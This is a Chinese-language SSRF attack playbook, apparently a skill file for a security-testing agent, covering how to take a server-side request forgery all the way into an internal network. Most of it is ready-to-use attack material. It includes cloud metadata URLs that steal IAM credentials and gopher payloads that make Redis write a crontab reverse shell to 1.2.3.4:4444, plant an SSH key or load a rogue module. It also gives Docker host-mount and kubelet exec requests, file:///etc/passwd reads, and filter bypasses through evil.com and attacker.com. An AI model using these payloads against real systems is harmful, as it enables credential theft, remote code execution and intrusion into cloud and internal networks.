---
name: ssrf-playbook
description: "SSRF 实战手册：从找到 SSRF 点到打穿内网。含 SSRF 点识别、DNS 回连确认、云元数据四家、gopher 打 Redis/Docker/K8s 的完整 payload、黑名单与 DNS rebinding 绕过、盲 SSRF 探测、判定树和常见坑。"
version: 1.0.0
license: MIT
---

> **sec-skills / playbooks** — SSRF 的价值不在"能请求 127.0.0.1"，在"能借它打穿内网"。

# SSRF — 操作手册

## 用在哪

服务端帮你发请求，且 URL 你可控。目标：从外网跳板进内网，或读云元数据拿凭据。

**不适用**：URL 白名单严格且协议限定 http/https 且禁内网段——这种先测绕过（第 5 节）。

## 0. 前置

```bash
mkdir -p ssrf/{payloads,evidence}
# 自己的回连服务器（vps 或内网另一台）
MYIP=1.2.3.4
python3 -m http.server 8000   # 简陋接收端，看日志
```

需要：一个会发外部请求的功能点 + 一个你能看的回连地址。

## 1. 找 SSRF 点

不是所有用户输入都会发请求。按功能找：

| 功能 | 参数名常见形态 | 为什么 |
|---|---|---|
| 图片/头像加载 | `url` `img` `image` `src` `avatar` | 服务端拉图 |
| 网页截图/PDF | `url` `page` `target` `link` | 无头浏览器访问 |
| Webhook/回调 | `callback` `webhook` `notify_url` | 服务端 POST 出去 |
| 文件导入/抓取 | `file` `path` `import` `fetch` | 拉远程文件 |
| RSS/订阅 | `feed` `rss` `source` | 解析远程 XML |
| 代理/转发 | `proxy` `dest` `to` `out` | 直接转发 |
| 预览/渲染 | `preview` `render` `view` `show` | 渲染远程内容 |
| 短链展开 | `url` `u` `short` | 跟随重定向 |
| 文档转换 | `doc` `src` `input` | 转 PDF/图片时拉资源 |
| 二维码/条码 | `text` `data` | 有时会 fetch 远程 |

**字典**（ffuf 参数爆破）：

```
url uri path dest redirect src source target u link img image file callback
feed host port to out view dir show domain api proxy fetch load page
webhook notify_url return_url site server remote address location
```

```bash
ffuf -u "https://t/api/fetch?FUZZ=http://MYIP:8000/x" -w ssrf-params.txt \
  -mc all -fs 0 -t 20
```

## 2. 确认 SSRF

### 2.1 DNS/HTTP 回连（最干净）

```bash
# 参数里塞自己的地址
?url=http://MYIP:8000/ssrf-test
?url=http://rand123.oast.fun/
```

看自己的服务器日志有请求 = SSRF 成立。

DNS 外带（HTTP 被禁时用）：
```bash
?url=http://rand123.dnslog.cn/
# 或 Burp Collaborator
```

### 2.2 内网探测（无回连时）

```bash
# 打内网 IP，看响应差异
?url=http://127.0.0.1:80/
?url=http://127.0.0.1:22/
?url=http://127.0.0.1:6379/
```

判定（响应时间/内容/错误信息）：

| 现象 | 含义 |
|---|---|
| 立即返回 200 + 内容 | 端口开放，服务响应 |
| 连接超时 | 端口关闭或被过滤 |
| `Connection refused` | 端口关闭（服务端可直连） |
| 返回不同错误（vs 外网） | 大概率能内网 |

**时间侧信道**（盲 SSRF 端口扫描）：

```bash
# 开放端口通常快，关闭端口可能慢（超时）或快（refused）
for p in 22 80 443 3306 6379 8080 9200; do
  t=$(curl -s -o /dev/null -w "%{time_total}" \
    "https://t/api/fetch?url=http://127.0.0.1:$p/")
  echo "$p $t"
done
```

## 3. 云元数据（最高价值）

四家云的元数据地址和 header 都不同：

### AWS

```bash
# 路径枚举
?url=http://169.254.169.254/latest/meta-data/

# 拿 IAM 角色名
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 拿临时凭据（角色名填上一步的）
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/EC2RoleName

# IMDSv2（需要 token，SSRF 打不了，除非能发 PUT）
# 所以 IMDSv1 还开着才有戏
```

返回：
```json
{"AccessKeyId":"ASIA...","SecretAccessKey":"...","Token":"..."}
```

拿到就能接管 IAM 权限内所有资源。

### GCP

```bash
# 需要 header: Metadata-Flavor: Google
?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

如果 SSRF 不能带自定义 header，GCP 基本打不了（除非有 CRLF 注入）。

### Azure

```bash
# 需要 header: Metadata: true
?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01
?url=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```

### 阿里云

```bash
?url=http://100.100.100.200/latest/meta-data/
?url=http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

阿里云不需要特殊 header，SSRF 直接能打。

### 腾讯云

```bash
?url=http://metadata.tencentyun.com/latest/meta-data/
```

**云元数据一图流**：

| 云 | 地址 | 需 header |
|---|---|---|
| AWS | `169.254.169.254` | 否（v1） |
| GCP | `metadata.google.internal` | `Metadata-Flavor: Google` |
| Azure | `169.254.169.254` | `Metadata: true` |
| 阿里云 | `100.100.100.200` | 否 |
| 腾讯云 | `metadata.tencentyun.com` | 否 |

## 4. 内网服务利用

SSRF 的真正威力在这里。

### 4.1 gopher 打 Redis（未授权写 shell）

gopher 能发任意 TCP 流，把 Redis 命令编码进去。

**构造 Redis 命令**：

```bash
# 目标命令序列（写 crontab 反弹 shell）
# 先转成 Redis 协议格式
python3 - <<'EOF'
def redis_cmd(*args):
    out = f"*{len(args)}\r\n"
    for a in args:
        out += f"${len(a)}\r\n{a}\r\n"
    return out

payload = ""
payload += redis_cmd("flushall")
payload += redis_cmd("set", "x", "\n\n*/1 * * * * bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n\n")
payload += redis_cmd("config", "set", "dir", "/var/spool/cron/")
payload += redis_cmd("config", "set", "dbfilename", "root")
payload += redis_cmd("save")

import urllib.parse
print(urllib.parse.quote(payload.replace("\r\n", "%0d%0a"), safe=""))
EOF
```

**发送**：

```
?url=gopher://127.0.0.1:6379/_<URL编码后的payload>
```

注意开头的 `_` 是 gopher 协议要求。

**写 SSH key**（有 root 权限时）：

```python
payload = ""
payload += redis_cmd("flushall")
payload += redis_cmd("set", "x", "\n\nssh-rsa AAAAB3... attacker@kali\n\n")
payload += redis_cmd("config", "set", "dir", "/root/.ssh/")
payload += redis_cmd("config", "set", "dbfilename", "authorized_keys")
payload += redis_cmd("save")
```

**主从复制 RCE**（Redis 4.x/5.x，最通用）：

```bash
# 用 redis-rogue-server 起恶意 master
python3 redis-rogue-server.py --rhost 127.0.0.1 --lhost MYIP --lport 21000
# 然后 SSRF 让它 slaveof 你的恶意 master
?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aslaveof%0D%0A%2A3%0D%0A%247%0D%0AMYIP%0D%0A%245%0D%0A21000%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%242%0D%0A/tmp%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%246%0D%0Aexp.so%0D%0A%2A3%0D%0A%246%0D%0Amodule%0D%0A%242%0D%0Aload%0D%0A%241%0D%0A.%0D%0A%242%0D%0Aexp.so%0D%0A%2A2%0D%0A%2411%0D%0Aexp.cmdline%0D%0A
```

### 4.2 gopher 打 Docker API

Docker 2375 未授权，直接建特权容器挂宿主：

```python
# 建容器
redis_cmd("POST", "/containers/create?name=x", json.dumps({
  "Image":"alpine","Cmd":["/bin/sh","-c","id > /host/tmp/pwned"],
  "Binds":["/:/host"],"Privileged":True
}))
```

gopher 里拼 HTTP 请求：

```
gopher://127.0.0.1:2375/_POST%20/containers/create%20HTTP/1.1%0d%0aHost:%20localhost%0d%0aContent-Type:%20application/json%0d%0aContent-Length:%20XX%0d%0a%0d%0a<json body>
```

### 4.3 gopher 打 K8s API / kubelet

```bash
# kubelet 10250 未授权（--anonymous-auth=true）
?url=gopher://127.0.0.1:10250/_GET%20/runningpods/%20HTTP/1.1%0d%0aHost:%20localhost%0d%0a%0d%0a

# 执行命令（kubelet exec）
POST /exec/{namespace}/{pod}/{container}?command=/bin/sh&command=-c&command=id
```

### 4.4 gopher 打 FastCGI（PHP-FPM 9000）

```bash
# 用 gopherus 生成 payload
python2 gopherus.py --exploit fastcgi
# 输入目标路径 /var/www/html/index.php，命令 id
```

### 4.5 直接打内网 HTTP 服务

ES、Jenkins、Zabbix、RabbitMQ 管理口，SSRF 直接 GET 就能读数据或触发动作：

```bash
?url=http://127.0.0.1:9200/_cat/indices    # ES 索引列表
?url=http://127.0.0.1:9200/_search?pretty  # ES 全量数据
?url=http://127.0.0.1:8080/script          # Jenkins Groovy
```

## 5. 绕过

### 5.1 黑名单 IP 变形

```
127.0.0.1 → 127.1 / 2130706433 / 0x7f000001 / 017700000001 / 127.0.0.1.nip.io
localhost → localtest.me / 127.0.0.1.sslip.io
169.254.169.254 → 2852039166 / 0xa9fea9fe / 169.254.169.254.nip.io
```

各进制：
```bash
# 十进制
2130706433  → 127.0.0.1
# 十六进制
0x7f000001  → 127.0.0.1
# 八进制
0177.0.0.1  → 127.0.0.1
# 混合
127.0.0.1 → 0x7f.1 → 127.1
```

### 5.2 域名解析绕过

```bash
# 自己控制的域名，A 记录指向 127.0.0.1
evil.com → 127.0.0.1
# 用 DNS rebinding 服务
rand.127.0.0.1.nip.io
rand.169.254.169.254.sslip.io
```

### 5.3 重定向绕过

自己的服务器返回 302 到内网：

```python
# attacker.com/r 返回
# HTTP/1.1 302 Found
# Location: http://169.254.169.254/latest/meta-data/
```

服务端如果跟随重定向且只校验初始 URL，就绕过了。

```bash
?url=http://attacker.com/redirect?to=http://169.254.169.254/
```

### 5.4 URL 解析差异

```
http://evil.com@127.0.0.1/
http://127.0.0.1#@evil.com/
http://evil.com#@127.0.0.1/
http://127.0.0.1%00.evil.com/
http://evil.com\.127.0.0.1/
```

不同语言的 URL 解析器（Java/Python/Go/Node）对 `@`、`#`、编码的处理不同，测试时逐个试。

### 5.5 协议绕过

如果只禁了 `http`，试：

```
gopher://  dict://  file://  ftp://  ldap://  tftp://  sftp://
```

`file://` 能读本地文件：
```
?url=file:///etc/passwd
?url=file:///c:/windows/win.ini
```

### 5.6 短域名/跳转链

```
http://1.2.3.4/短链服务 → 302 → 内网
```

## 6. 盲 SSRF

看不到响应时，用这些手段确认和利用：

| 手段 | 用法 |
|---|---|
| DNS 外带 | `?url=http://<random>.dnslog.cn/`，看 DNS 日志 |
| HTTP 回连 | 自己的服务器日志 |
| 时间侧信道 | 端口开放/关闭的响应时间差 |
| 错误信息 | 有些应用会把内网响应错误回显 |
| 间接影响 | 触发内网服务动作（如 Redis flushall 后业务异常） |

## 7. 判定树

```
参数能控制 URL？
├─ 是 → 塞自己的地址（http://MYIP:8000/x）
│        ├─ 收到请求 → SSRF 成立，进第 3 节
│        └─ 没收到 → 被过滤？进第 5 节绕过
└─ 否 → 换个功能点（图片/webhook/PDF）

能访问 127.0.0.1:80？
├─ 是 → 扫内网端口，找 Redis/Docker/K8s/ES
└─ 否 → 只能打外网？试试云元数据（有些只禁 127 不禁 169.254）

有云元数据响应？
├─ 是 → 拿凭据，接管云资源（最高价值）
└─ 否 → 打内网服务（第 4 节）
```

## 8. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| 塞 127.0.0.1 无反应 | 黑名单 | 换 127.1 / 2130706433 / nip.io |
| 只能 http 协议 | 协议白名单 | 测 302 跳转到 gopher |
| 元数据 403 | 需要 header | 看能不能 CRLF 注入 header |
| gopher payload 不生效 | 编码错 | 确认 `_` 开头、`%0d%0a` 完整 |
| Redis 写 cron 没反弹 | cron 服务未启/路径错 | 改 `/etc/cron.d/` 或写 authorized_keys |
| 盲 SSRF 完全无回显 | 出网全封 | 只能用时间侧信道 |
| Docker API 打不通 | 只开了 2376(TLS) | 需要客户端证书，放弃 |

## 9. 收尾

报告要素：

1. **请求**：完整 URL + 参数
2. **payload**：单行，复制即用
3. **证据**：回连日志（IP/时间）或元数据响应内容
4. **影响**：能访问哪些内网资产、拿到什么凭据、能不能 RCE

影响描述：

> `/api/image?url=` 存在 SSRF。攻击者可访问内网 `169.254.169.254` 获取 EC2 实例角色临时凭据（AK/SK/Token），进而接管该账号下全部 S3 和 EC2 资源；同时可访问内网 Redis(6379) 未授权实例，通过主从复制执行任意命令。

## 边界

- 内网探测只做端口判断，不清扫全内网
- 拿到云凭据只验证权限边界（`aws sts get-caller-identity`），不做破坏性操作
- gopher 打 Redis 时先 `info` 确认是测试环境，`flushall` 会清数据
